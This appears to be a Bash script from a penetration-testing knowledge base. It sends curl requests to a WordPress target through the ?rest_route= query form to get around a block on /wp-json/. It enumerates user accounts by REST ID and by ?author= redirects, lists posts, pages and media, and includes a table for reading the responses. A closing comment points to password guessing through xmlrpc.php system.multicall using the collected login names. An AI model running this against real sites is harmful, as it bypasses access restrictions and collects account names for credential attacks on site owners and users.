#!/usr/bin/env bash
# WordPress REST API：用 ?rest_route= 查询参数形式绕过对 /wp-json/ 路径前缀的封锁
# 只读探测，无任何写操作。改 T 即可。
# 与「wordpress-rest-api-未授权信息收割-用户枚举-全量页面媒体-版本指纹」(kb 178) 配合：
# 178 走 /wp-json/ 路径；当该前缀被 403/401/404 封死时用本脚本改道。

T="${T:-https://TARGET}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"
C=(curl -sS -k --max-time 20 -H "User-Agent: $UA" -H "Accept: application/json")

echo "== 0. 基线：确认站点是 WordPress，并确认 /wp-json/ 确实被封 =="
"${C[@]}" -o /dev/null -w '  GET /            -> %{http_code} %{size_download}B\n' "$T/"
"${C[@]}" -o /dev/null -w '  GET /readme.html-> %{http_code} %{size_download}B\n' "$T/readme.html"     # 版本（未删则泄露）
"${C[@]}" -o /tmp/wpjson.out -w '  GET /wp-json/   -> %{http_code} %{size_download}B\n' "$T/wp-json/"
head -c 200 /tmp/wpjson.out; echo

echo "== 1. 关键一步：路径形式被封后，改走查询参数形式 =="
"${C[@]}" -w '\n  [users] %{http_code} %{size_download}B\n' \
  "$T/?rest_route=/wp/v2/users&per_page=100" -o /tmp/users.json
head -c 600 /tmp/users.json; echo

echo "== 2. 路由表 + namespaces（找自研路由，往往比 wp/v2 更值钱）=="
"${C[@]}" -w '\n  [routes] %{http_code} %{size_download}B\n' \
  "$T/?rest_route=/" -o /tmp/routes.json
python3 - <<'PY' 2>/dev/null || true
import json
d=json.load(open('/tmp/routes.json'))
ns=d.get('namespaces',[]); r=d.get('routes',{})
print("  namespaces:", ns)
print("  routes:", len(r))
PY

echo "== 3. 按自增 ID 逐个确认账号真实存在（可证伪：不存在的 ID 返回 rest_user_invalid_id / 404）=="
for i in $(seq 1 12); do
  code=$("${C[@]}" -o /tmp/u.json -w '%{http_code}' "$T/?rest_route=/wp/v2/users/$i")
  [ "$code" = "200" ] && printf '  id=%-2s 200 %s\n' "$i" "$(head -c 160 /tmp/u.json)"
done

echo "== 4. 第二路交叉验证：/?author=N 301 -> /author/<slug>/（不依赖 REST）=="
for i in $(seq 1 12); do
  "${C[@]}" -o /dev/null -D - "$T/?author=$i" 2>/dev/null | awk -v i="$i" '
    /^HTTP\//{c=$2} /^[Ll]ocation:/{if(c=="301"||c=="302") printf "  author=%s -> %s\n", i, $2}'
done

echo "== 5. 同法收割公开内容面（把 users 换成 posts/pages/media/categories/tags）=="
for ep in posts pages media categories tags; do
  "${C[@]}" -o /dev/null -w "  /wp/v2/$ep -> %{http_code} %{size_download}B\n" \
    "$T/?rest_route=/wp/v2/$ep&per_page=100"
done

echo "== 6. 阴性对照：证明「不是路由不存在」=="
"${C[@]}" -w '\n  [context=edit] %{http_code}\n' "$T/?rest_route=/wp/v2/users&context=edit" -o /tmp/ctx.json
cat /tmp/ctx.json; echo          # 期望 401 {"code":"rest_forbidden_context",...}
"${C[@]}" -w '\n  [bogus route] %{http_code} %{size_download}B\n' "$T/?rest_route=/wp/v2/nope_zzz" -o /dev/null
                                 # 期望 404 {"code":"rest_no_route"} —— 与上面的 401 对比即可定性

# ── 判读表 ─────────────────────────────────────────────────────────────
# /wp-json/...           403 + nginx/HTML 页   → 拦截在路径前缀层，rest_route 值得试
# /?rest_route=...       200 + application/json → 绕过成立，读取面匿名开放
#                        401 rest_forbidden_context → 路由存在，仅编辑上下文要权限（正常）
#                        404 rest_no_route  → REST 被禁/路由拼错（试用 /index.php?rest_route= 或 /?rest_route=%2Fwp%2Fv2%2Fusers）
#                        403 + HTML 拦截页   → 查询参数也被拦，或出口 IP 被封
# users 返回 []                               → 可能只暴露「有已发布文章」的用户，改用 ?author=N 遍历补判
# 后续：拿到 slug(登录名) 后，口令验证走 xmlrpc.php system.multicall（见 kb 177），
#       注意别把 rest_route 绕过当成 users 端点本身的鉴权漏洞上报。
